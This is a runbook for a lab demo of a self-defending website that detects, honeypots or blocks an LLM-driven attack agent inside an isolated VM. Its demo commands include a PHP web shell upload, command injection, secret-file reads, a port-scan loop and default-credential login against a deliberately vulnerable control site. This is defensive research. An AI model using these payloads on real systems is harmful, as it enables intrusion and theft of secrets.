# Demo runbook - ARTeX attack on a self-defending website

This is the end-to-end script for the lab demonstration. Everything runs inside the isolated Kali VM
(`192.168.80.128`, user `kali`), on VMware VMnet8 NAT.

> Safety: only the lab VM is targeted. The site's `/vuln/exec` only echoes the command and `/vuln/upload`
> only stores the body (never executed). ARTEX is used only inside the VM against `127.0.0.1`.

## 0. Using the website

```bash
cd ~/artex_target
cp config.example.json config.local.json
# edit config.local.json: SMTP username/password/to, firewall.enabled (true only if you want OS-level blocking)
# containment_mode is "honeypot" in config.example.json (silent diversion); set "block" for HTTP 403 + optional iptables
sudo python3 -m site_app.run --config config.local.json --port 80
```

Check it:
- site: `http://192.168.80.128/` (or `http://127.0.0.1/` from inside the VM)
- admin status (loopback): `curl -s http://127.0.0.1/admin/status` (add `-H "X-Admin-Token: $ARTEX_ADMIN_TOKEN"` when `admin_token` is set)
- reset between runs (loopback): `curl -s 'http://127.0.0.1/admin/release?ip=127.0.0.1'`, `curl -s http://127.0.0.1/admin/unlock`
- honeypot log: `honeypot/interactions.jsonl` (summary in `/admin/status` under `honeypot` and `honeypotted`)

**Admin token (important for live runs).** ARTEX runs on the same VM, so its requests arrive from
`127.0.0.1` - the same address as the admin console. Without a token a bot could call
`/admin/release?ip=127.0.0.1` and free itself from the honeypot. Set `"admin_token": "<long-random-string>"`
in `config.local.json` (or `export ARTEX_ADMIN_TOKEN=...`): every `/admin` request must then present it via
`-H "X-Admin-Token: <token>"` or `?token=<token>`, and requests without it get HTTP 403.

The port-scan sentinel listens on 18 decoy ports unless busy:
`21 23 25 111 135 139 445 1433 3306 3389 5900 6379 8000 8008 8081 8443 9000 9090`.
Ports 22 (sshd) and 5432 (PostgreSQL) are excluded on purpose.

## 1. Honeypot demonstration (containment_mode "honeypot", the default)

In this mode a detected bot is **not** told it was caught: it is silently diverted into the decoy environment
and every request from its IP is answered by `site_app/honeypot.py` until an operator releases the IP. No
iptables DROP is installed (that would cut the bot off from the honeypot).

```bash
# make sure the run uses containment_mode "honeypot" in config.local.json

# 1) trigger detection: ARTEX User-Agent -> AOF_USER_AGENT (a containment rule) -> honeypot_divert
curl -s -A 'artex-agent/0.9' 'http://127.0.0.1/vuln/exec?cmd=id'
#    the reply is the decoy answer (fake www-data, "Command output"), not the real flag

# 2) follow-up requests from the same IP stay inside the honeypot (sticky per IP)
curl -s http://127.0.0.1/.env            # honey-token decoy -> logs HONEYTOKEN_HIT, returns HONEYTOKEN_* fake secrets
curl -s http://127.0.0.1/config.php.bak
curl -s http://127.0.0.1/api/keys
curl -s 'http://127.0.0.1/vuln/upload?name=shell.php' --data '<?php system($_GET["cmd"]); ?>'
curl -s 'http://127.0.0.1/uploads/shell.php'     # served inert from honeypot/uploads/, never executed
curl -s -X POST http://127.0.0.1/login --data 'username=x&password=y'   # fake "Welcome back, admin"
curl -s http://127.0.0.1/wp-admin        # fake admin dashboard (NOTE: /admin is the real loopback console)
curl -s http://127.0.0.1/                # fake home page

# 3) inspect what the honeypot saw
curl -s http://127.0.0.1/admin/status    # "honeypotted": ["127.0.0.1"], "honeypot": {interactions, by_kind, honeytokens_touched}
#    expected: honeytokens_touched includes hop_env, hop_config_bak, hop_api_keys
#    "vuln_locked": true - the real /vuln/exec and /vuln/upload are locked while engaged
tail -n 20 honeypot/interactions.jsonl

# 4) release: stop diverting the IP and re-enable the real endpoints
curl -s 'http://127.0.0.1/admin/release?ip=127.0.0.1'   # -> release_honeypot
curl -s http://127.0.0.1/admin/unlock                   # -> ok
curl -s http://127.0.0.1/                               # back to the real site
```

What to point out during the demo:

- `HONEYTOKEN_HIT` (signature, severity 85, T1552 Unsecured Credentials) fires when a honeypotted source touches
  `/.env`, `/config.php.bak`, `/api/keys`, `/api/v1/users`, `/api/v1/secrets`, `/backup.zip` or `/db.sql`; the
  values (`HONEYTOKEN_*`) and the decoy flag `FLAG{honeypot_decoy_6d1f02a9e4}` are fake and exist only in the
  honeypot.
- The bot cannot escape: it only ever gets canned HTTP responses (no real process or shell), decoy uploads live
  inert under `honeypot/uploads/`, the real state and the real flag `FLAG{artex_lab_demo_7f3c9a}` are untouched,
  and the diversion is sticky per source IP until `/admin/release?ip=<ip>`.
- `/admin/unlock` re-enables the real vulnerable endpoints after the demo.
- Caveat: in `site_app/webapp.py` the `/admin*` prefix is the real loopback-only admin console and bypasses the
  honeypot, so `curl http://127.0.0.1/admin` from loopback returns `not found`; use `/wp-admin` or `/dashboard`
  to see the decoy admin dashboard.

## 2. Block-mode demonstration (containment_mode "block")

Set `"containment_mode": "block"` in `config.local.json` and restart the site. Here the source gets HTTP 403 and,
for non-loopback sources with `firewall.enabled`, an iptables DROP in the `ARTEX_DEFENCE` chain.

```bash
# benign browsing (no alerts)
curl -s http://127.0.0.1/ http://127.0.0.1/about http://127.0.0.1/products

# ARTEX User-Agent (signature) -> finding; AOF_USER_AGENT is a containment rule -> block_http_403
curl -s -A 'artex-agent/0.9' http://127.0.0.1/

# subsequent requests are 403
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1/

# reset, then port scan sentinel (RECON) - sentinel ports only
curl -s 'http://127.0.0.1/admin/release?ip=127.0.0.1'; curl -s http://127.0.0.1/admin/unlock
for p in 21 23 25 445 3306 3389 6379; do (echo > /dev/tcp/127.0.0.1/$p) 2>/dev/null; done

# reset, then injection -> EXPLOIT -> immediate block (403 from the same request)
curl -s 'http://127.0.0.1/admin/release?ip=127.0.0.1'; curl -s http://127.0.0.1/admin/unlock
curl -s -o /dev/null -w '%{http_code}\n' 'http://127.0.0.1/vuln/exec?cmd=id'

# subsequent requests are 403
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1/
```

After detection the inbox receives the alert email (or, in dry-run, `outbox/*.eml`), and `reports/` gets
`incidents.json`, `findings.json`, `report.html` and `manifest.json`.

## 3. Live ARTEX attack

See `scripts/setup_kali_artex.sh` for installing ARTEX on the VM (Go + Node + PostgreSQL; Docker is not required).
The LLM is configured inside ARTEX through its profile API (Anthropic-compatible gateway by default; the key is
read from the environment and never committed):

```bash
ADMIN_PASSWORD='<choose>' ARTEX_ROUTER_KEY='<llm-key>' sh scripts/configure_artex_agentrouter.sh
~/artex_target/scripts/start_artex_lab.sh
```

Start ARTEX (`cd ~/ARTEX && ./start.sh` or the Docker compose route), open the console at `http://127.0.0.1:8787`,
add an asset with target `http://127.0.0.1` (or `http://127.0.0.1:80`) and the goal
"find and exploit vulnerabilities on the lab website", then watch the site's `/admin/status`, the inbox and
`reports/`.

Expected sequence on the site: `AOF_USER_AGENT` / `SCAN_PORTS` / `HTTP_VELOCITY` (RECON) -> `INJECTION_ATTEMPT`
or `WEB_SHELL_DROP` (EXPLOIT/SHELL) -> `TOOL_CHAIN` -> containment:
- in `"honeypot"` mode: `honeypot_divert`, `lock_vulnerable_endpoints`; the agent's later probing (including
  `/api/keys`, `/.env`, `/backup.zip`, `/api/v1/secrets`) is answered from the decoy and touching a honey-token
  adds `HONEYTOKEN_HIT`; the agent appears to succeed but only sees fake data;
- in `"block"` mode: `block_http_403`, `lock_vulnerable_endpoints`, optionally `iptables_drop(ARTEX_DEFENCE)`;
then the operator email.

In honeypot mode, expect `/admin/status` to list the agent's source IP under `honeypotted`, with `honeypot`
`by_kind` counts (`fake_exec`, `fake_upload`, `fake_admin`, `fake_login_ok`, `HONEYTOKEN_HIT`, ...) and
`honeytokens_touched`. Release with `/admin/release?ip=<source-ip>` and `/admin/unlock` when finished.

## 4. Reset after the demo

```bash
curl -s 'http://127.0.0.1/admin/release?ip=127.0.0.1'
curl -s http://127.0.0.1/admin/unlock
```

If ARTEX connected from another address, release that IP the same way. If a firewall rule was installed in block
mode for a Docker/NAT address, release it with the same `/admin/release?ip=<ip>` command (or
`sudo iptables -D ARTEX_DEFENCE -s <ip> -j DROP`). Decoy uploads and the interaction log can be cleared between
runs with `rm -rf honeypot/uploads/* honeypot/interactions.jsonl` (optional).

## 5. Side-by-side proof: undefended control site vs defended site

The VM also runs an **undefended control website** on `127.0.0.1:8082` (`site_undefended/`): same pages and
endpoints as the defended site, but with no detection, no honeypot and no blocking - and the vulnerabilities are
real. Use it to show that ARTEX *can* crack an ordinary vulnerable site, and that the defended site on port 80 is
what stops the same attack.

```bash
# start it (loopback only; root holds flag.txt, uploads/, intrusion.log, loot.json)
python3 -m site_undefended --host 127.0.0.1 --port 8082 --root ~/undefended_site

# 1) what an attacker gets on the undefended site (control flag: FLAG{undefended_control_9c4e1b7a})
curl -s 'http://127.0.0.1:8082/vuln/exec?cmd=cat%20flag.txt'   # real command execution -> flag
curl -s http://127.0.0.1:8082/.env                              # DB password, API keys, flag
curl -s http://127.0.0.1:8082/api/v1/secrets                    # flag + keys (JSON)
curl -s -c /tmp/c.txt -d 'username=admin&password=admin' http://127.0.0.1:8082/login
curl -s -b /tmp/c.txt http://127.0.0.1:8082/admin               # admin page -> flag + keys
curl -s http://127.0.0.1:8082/loot                              # capture log + flag

# 2) point ARTEX at http://127.0.0.1:8082 (undefended) -> it captures FLAG{undefended_control_9c4e1b7a}
# 3) point ARTEX at http://127.0.0.1 (defended, port 80) -> it is detected, diverted into the honeypot,
#    only sees the decoy flag FLAG{honeypot_decoy_6d1f02a9e4}; the real flag FLAG{artex_lab_demo_7f3c9a} stays safe
```

Expected contrast:

| | Undefended control (`127.0.0.1:8082`) | Defended site (`127.0.0.1:80`) |
|---|---|---|
| `/vuln/exec?cmd=cat flag.txt` | runs for real, returns `FLAG{undefended_control_9c4e1b7a}` | detected (`INJECTION_ATTEMPT`), source diverted to honeypot, fake `uid=33(www-data)` output |
| `/.env`, `/api/keys`, `/api/v1/secrets` | real keys, DB password, control flag | honey-token decoys (`HONEYTOKEN_*`, `FLAG{honeypot_decoy_6d1f02a9e4}`), `HONEYTOKEN_HIT` raised |
| `/login` admin/admin | real admin session, `/admin` shows the flag | no real admin page for the bot; fake "Welcome back, admin" decoy |
| blocking / alerting | none | `honeypot_divert`, `lock_vulnerable_endpoints`, email (or dry-run outbox) |

The undefended site is bound to `127.0.0.1` only and is lab-only; never expose it outside the isolated VM.
